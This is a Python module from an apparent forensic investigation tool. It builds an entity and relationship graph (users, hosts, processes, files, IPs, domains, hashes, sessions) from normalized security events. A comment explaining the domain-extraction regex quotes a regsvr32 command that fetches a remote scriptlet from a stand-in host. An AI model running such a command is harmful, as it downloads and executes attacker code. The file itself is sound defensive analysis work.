"""
Basic entity/relationship extraction (project section 19/15). This is a
deterministic pass over normalized events - not NLP/NER - that upserts
Entity rows (user/host/process/file/ip/domain/hash/session) and Relationship
edges between them. This relational graph is the Phase-1 stand-in for the
future Neo4j knowledge graph (see backend/app/graph and Phase 2 in the
roadmap).

Every extraction rule here is a plain, explainable pattern match over
already-normalized fields (dict lookups / regex on a known field) - never
inference - so every edge can be traced back to the exact event that
produced it via `source_event_id`.
"""
import re

from sqlalchemy import func
from sqlalchemy.orm import Session

from app.models.entity import Entity
from app.models.forensic_event import ForensicEvent
from app.models.relationship import Relationship

# Best-effort domain extraction from command lines / file paths (e.g. a URL
# embedded in a `regsvr32 /i:http://evil.example/a.sct` command). Simple and
# deterministic: not full URL parsing, just a bare hostname-shaped match.
_DOMAIN_RE = re.compile(
    r"(?:https?://)?(?P<domain>[a-zA-Z0-9](?:[a-zA-Z0-9-]{0,61}[a-zA-Z0-9])?"
    r"(?:\.[a-zA-Z0-9](?:[a-zA-Z0-9-]{0,61}[a-zA-Z0-9])?){1,}\.[a-zA-Z]{2,})"
)
_SESSION_KEYS = ("session_id", "sessionid", "logon_id", "logonid")

# Entity types whose identity is case-insensitive in the real world (Windows
# hostnames/usernames/process names, hex hash digests, domain names) - two
# events spelling the same entity differently ("HOST-A" vs "host-a",
# "PowerShell.exe" vs "powershell.exe") must resolve to the *same* Entity
# row, never create a silent near-duplicate. File paths and session/token
# identifiers are left case-sensitive since case can be semantically
# significant there (e.g. Linux paths, opaque session tokens). The
# *display* name keeps whatever casing was first seen - only the identity
# lookup is normalized - so labels stay human-readable rather than being
# forced to lowercase.
_CASE_INSENSITIVE_ENTITY_TYPES = {"user", "host", "process", "domain", "hash"}


def _lookup_key(entity_type: str, name: str) -> str:
    key = name.strip()
    if entity_type in _CASE_INSENSITIVE_ENTITY_TYPES:
        key = key.casefold()
    return key


def _get_or_create_entity(db: Session, cache: dict, investigation_id: str, entity_type: str, name: str, ts) -> Entity | None:
    if not name:
        return None
    name = name.strip()
    if not name:
        return None
    lookup_key = _lookup_key(entity_type, name)
    key = (entity_type, lookup_key)
    if key in cache:
        entity = cache[key]
    else:
        query = db.query(Entity).filter(Entity.investigation_id == investigation_id, Entity.entity_type == entity_type)
        if entity_type in _CASE_INSENSITIVE_ENTITY_TYPES:
            query = query.filter(func.lower(Entity.name) == lookup_key)
        else:
            query = query.filter(Entity.name == name)
        entity = query.first()
        if entity is None:
            # Stores the name exactly as first seen (only trimmed) - later
            # events referring to the same entity under a different case
            # resolve to this same row via `lookup_key` without renaming it.
            entity = Entity(investigation_id=investigation_id, entity_type=entity_type, name=name, first_seen=ts, last_seen=ts)
            db.add(entity)
            db.flush()
        cache[key] = entity

    if ts is not None:
        if entity.first_seen is None or ts < entity.first_seen:
            entity.first_seen = ts
        if entity.last_seen is None or ts > entity.last_seen:
            entity.last_seen = ts
    return entity


def _link(
    db: Session,
    edge_keys: set,
    investigation_id: str,
    source: Entity | None,
    target: Entity | None,
    rel_type: str,
    event_id: str,
) -> None:
    """Adds an edge unless an identical one exists. `edge_keys` tracks edges already
    persisted OR pending in this run (the session runs with autoflush off, so a DB
    query alone would miss pending rows and violate the unique constraint)."""
    if source is None or target is None or source.id == target.id:
        return
    key = (source.id, target.id, rel_type)
    if key in edge_keys:
        return
    edge_keys.add(key)
    db.add(
        Relationship(
            investigation_id=investigation_id,
            source_entity_id=source.id,
            target_entity_id=target.id,
            relationship_type=rel_type,
            source_event_id=event_id,
        )
    )


def _extract_domain(*texts: str | None) -> str | None:
    """Returns the first domain-shaped token found across the given texts, if any."""
    for text in texts:
        if not text:
            continue
        match = _DOMAIN_RE.search(text)
        if match:
            return match.group("domain").lower()
    return None


def _extract_session_id(raw_event: dict | None) -> str | None:
    if not isinstance(raw_event, dict):
        return None
    # Direct top-level key, or nested under parsed_fields (TextLogParser).
    for source in (raw_event, raw_event.get("parsed_fields") if isinstance(raw_event.get("parsed_fields"), dict) else None):
        if not source:
            continue
        for key in _SESSION_KEYS:
            if source.get(key):
                return str(source[key])
    return None


def extract_entities_and_relationships(db: Session, investigation_id: str, evidence_file_id: str | None = None) -> None:
    """Runs entity/relationship extraction over events for an investigation
    (optionally scoped to a single just-ingested evidence file)."""
    query = db.query(ForensicEvent).filter(ForensicEvent.investigation_id == investigation_id)
    if evidence_file_id:
        query = query.filter(ForensicEvent.evidence_file_id == evidence_file_id)
    events = query.all()

    cache: dict = {}
    edge_keys: set = {
        (src, dst, rtype)
        for src, dst, rtype in db.query(
            Relationship.source_entity_id, Relationship.target_entity_id, Relationship.relationship_type
        )
        .filter(Relationship.investigation_id == investigation_id)
        .all()
    }

    for event in events:
        user_e = _get_or_create_entity(db, cache, investigation_id, "user", event.user, event.timestamp)
        host_e = _get_or_create_entity(db, cache, investigation_id, "host", event.host, event.timestamp)
        process_e = _get_or_create_entity(db, cache, investigation_id, "process", event.process_name, event.timestamp)
        parent_e = _get_or_create_entity(db, cache, investigation_id, "process", event.parent_process, event.timestamp)
        file_e = _get_or_create_entity(db, cache, investigation_id, "file", event.file_path, event.timestamp)
        src_ip_e = _get_or_create_entity(db, cache, investigation_id, "ip", event.source_ip, event.timestamp)
        dst_ip_e = _get_or_create_entity(db, cache, investigation_id, "ip", event.destination_ip, event.timestamp)

        domain_name = _extract_domain(event.command_line, event.file_path)
        domain_e = _get_or_create_entity(db, cache, investigation_id, "domain", domain_name, event.timestamp)

        session_id = _extract_session_id(event.raw_event)
        session_e = _get_or_create_entity(db, cache, investigation_id, "session", session_id, event.timestamp)

        _link(db, edge_keys, investigation_id, user_e, host_e, "logged_into", event.id)
        _link(db, edge_keys, investigation_id, parent_e, process_e, "spawned", event.id)
        _link(db, edge_keys, investigation_id, host_e, process_e, "executed", event.id)
        _link(db, edge_keys, investigation_id, process_e, file_e, "created", event.id)
        _link(db, edge_keys, investigation_id, process_e, dst_ip_e, "connected_to", event.id)
        _link(db, edge_keys, investigation_id, src_ip_e, host_e, "connected_to", event.id)
        _link(db, edge_keys, investigation_id, process_e, domain_e, "connected_to", event.id)
        _link(db, edge_keys, investigation_id, user_e, session_e, "has_session", event.id)
        _link(db, edge_keys, investigation_id, session_e, host_e, "session_on_host", event.id)

        # One hash entity + edge per algorithm present on the event (e.g. sha256, md5).
        for _algo, value in (event.hashes or {}).items():
            hash_e = _get_or_create_entity(db, cache, investigation_id, "hash", value, event.timestamp)
            anchor = file_e or process_e
            _link(db, edge_keys, investigation_id, anchor, hash_e, "has_hash", event.id)

    db.flush()
